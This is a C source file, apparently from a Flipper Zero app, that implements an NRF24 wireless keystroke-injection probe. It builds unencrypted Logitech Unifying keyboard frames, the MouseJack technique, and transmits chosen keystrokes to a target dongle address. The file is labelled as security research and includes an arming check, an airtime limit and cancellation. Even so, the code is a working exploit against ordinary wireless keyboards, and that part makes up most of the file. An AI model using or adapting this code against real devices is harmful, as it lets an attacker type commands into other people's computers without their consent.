/**
 * NRF24 Inject Probe
 *
 * NRF24 keystroke injection for wireless keyboard/mouse security research.
 * Requires external NRF24 module connected to Flipper.
 */

#include "../probes.h"
#include "../../../helpers/external_radio.h"
#include <furi.h>
#include <string.h>

#define TAG "ProbeNRF24"

// Logitech Unifying unencrypted keyboard frame (MouseJack research):
// [0]=0x00 device idx, [1]=0xC1 frame type, [2]=modifiers, [3..8]=keycodes,
// [9]=checksum = two's complement of the sum of bytes 0..8.
#define NRF24_LOGITECH_KEY_FRAME_SIZE 10

static void nrf24_build_key_frame(uint8_t* frame, uint8_t keycode) {
    memset(frame, 0, NRF24_LOGITECH_KEY_FRAME_SIZE);
    frame[0] = 0x00;
    frame[1] = 0xC1;
    frame[2] = 0x00;     // no modifiers
    frame[3] = keycode;  // first key slot
    uint8_t sum = 0;
    for (int j = 0; j < NRF24_LOGITECH_KEY_FRAME_SIZE - 1; j++) {
        sum += frame[j];
    }
    frame[NRF24_LOGITECH_KEY_FRAME_SIZE - 1] = (uint8_t)(0x100 - sum);
}

void handle_nrf24_inject_tx(FlockBridgeApp* app, const uint8_t* buffer, size_t length) {
    // Authorisation gate: refuse before parsing unless armed on the Flipper
    if (!flock_probe_check_armed(app)) return;

    notification_message(app->notifications, &sequence_blink_magenta_10);
    notification_message(app->notifications, &sequence_blink_magenta_10);

    FlockNrf24InjectPayload nrf_payload;
    if (!flock_protocol_parse_nrf24_inject(buffer, length, &nrf_payload)) {
        flock_probe_send_error(app, FLOCK_ERR_INVALID_PARAM, "Invalid NRF24 inject parameters");
        return;
    }

    FURI_LOG_I(TAG, "NRF24 Inject TX: addr=%02X:%02X:%02X:%02X:%02X, %u keystrokes",
        nrf_payload.address[0], nrf_payload.address[1], nrf_payload.address[2],
        nrf_payload.address[3], nrf_payload.address[4], nrf_payload.keystroke_len);

    // Validate parameters
    if (nrf_payload.keystroke_len == 0 || nrf_payload.keystroke_len > 64) {
        flock_probe_send_error(app, FLOCK_ERR_INVALID_PARAM, "NRF24 keystroke count invalid");
        return;
    }

    // Check if external radio module is available
    if (!app->external_radio || !external_radio_is_connected(app->external_radio)) {
        flock_probe_send_error(app, FLOCK_ERR_HARDWARE_FAIL, "NRF24 module not connected");
        return;
    }

    // Check for NRF24 inject capability
    uint32_t caps = external_radio_get_capabilities(app->external_radio);
    if (!(caps & EXT_RADIO_CAP_NRF24_INJECT)) {
        flock_probe_send_error(app, FLOCK_ERR_HARDWARE_FAIL, "NRF24 not supported by radio");
        return;
    }

    const uint8_t NRF24_CHANNEL = 5;
    const uint32_t KEYSTROKE_DELAY_MS = 50;

    FURI_LOG_I(TAG, "NRF24: configuring for channel %u", NRF24_CHANNEL);

    // Build configuration command: [channel][address 5 bytes]
    uint8_t config_cmd[6];
    config_cmd[0] = NRF24_CHANNEL;
    memcpy(&config_cmd[1], nrf_payload.address, 5);

    if (!flock_probe_ext_command(app, ExtRadioCmdNrf24Config, config_cmd, 6,
            FLOCK_PROBE_EXT_ACK_TIMEOUT_MS)) {
        FURI_LOG_E(TAG, "NRF24: failed to configure");
        return;
    }

    uint32_t start_tick = furi_get_tick();

    // Send each keystroke (key down, then key up)
    for (uint8_t i = 0; i < nrf_payload.keystroke_len; i++) {
        if (probe_runtime_cancel_requested(app)) break;
        if ((furi_get_tick() - start_tick) > furi_ms_to_ticks(FLOCK_PROBE_MAX_AIRTIME_MS)) {
            FURI_LOG_W(TAG, "NRF24: airtime cap reached after %u keystrokes", i);
            flock_probe_send_error(app, FLOCK_ERR_TIMEOUT, "NRF24 inject exceeded max airtime");
            return;
        }

        uint8_t keystroke = nrf_payload.keystrokes[i];
        uint8_t payload[NRF24_LOGITECH_KEY_FRAME_SIZE];

        // Key down. The radio replies TX-done or NACK per frame.
        nrf24_build_key_frame(payload, keystroke);
        if (!flock_probe_ext_command(app, ExtRadioCmdNrf24Tx, payload, sizeof(payload),
                FLOCK_PROBE_EXT_ACK_TIMEOUT_MS)) {
            FURI_LOG_W(TAG, "NRF24: key 0x%02X not transmitted", keystroke);
            return;
        }
        FURI_LOG_D(TAG, "NRF24: sent key 0x%02X", keystroke);
        furi_delay_ms(10);

        // Key up (all keys released)
        nrf24_build_key_frame(payload, 0x00);
        if (!flock_probe_ext_command(app, ExtRadioCmdNrf24Tx, payload, sizeof(payload),
                FLOCK_PROBE_EXT_ACK_TIMEOUT_MS)) {
            FURI_LOG_W(TAG, "NRF24: key-up after 0x%02X not transmitted", keystroke);
            return;
        }
        furi_delay_ms(KEYSTROKE_DELAY_MS);
    }

    FURI_LOG_I(TAG, "NRF24 Inject TX complete: %u keystrokes sent", nrf_payload.keystroke_len);
    flock_probe_send_ok(app);
}
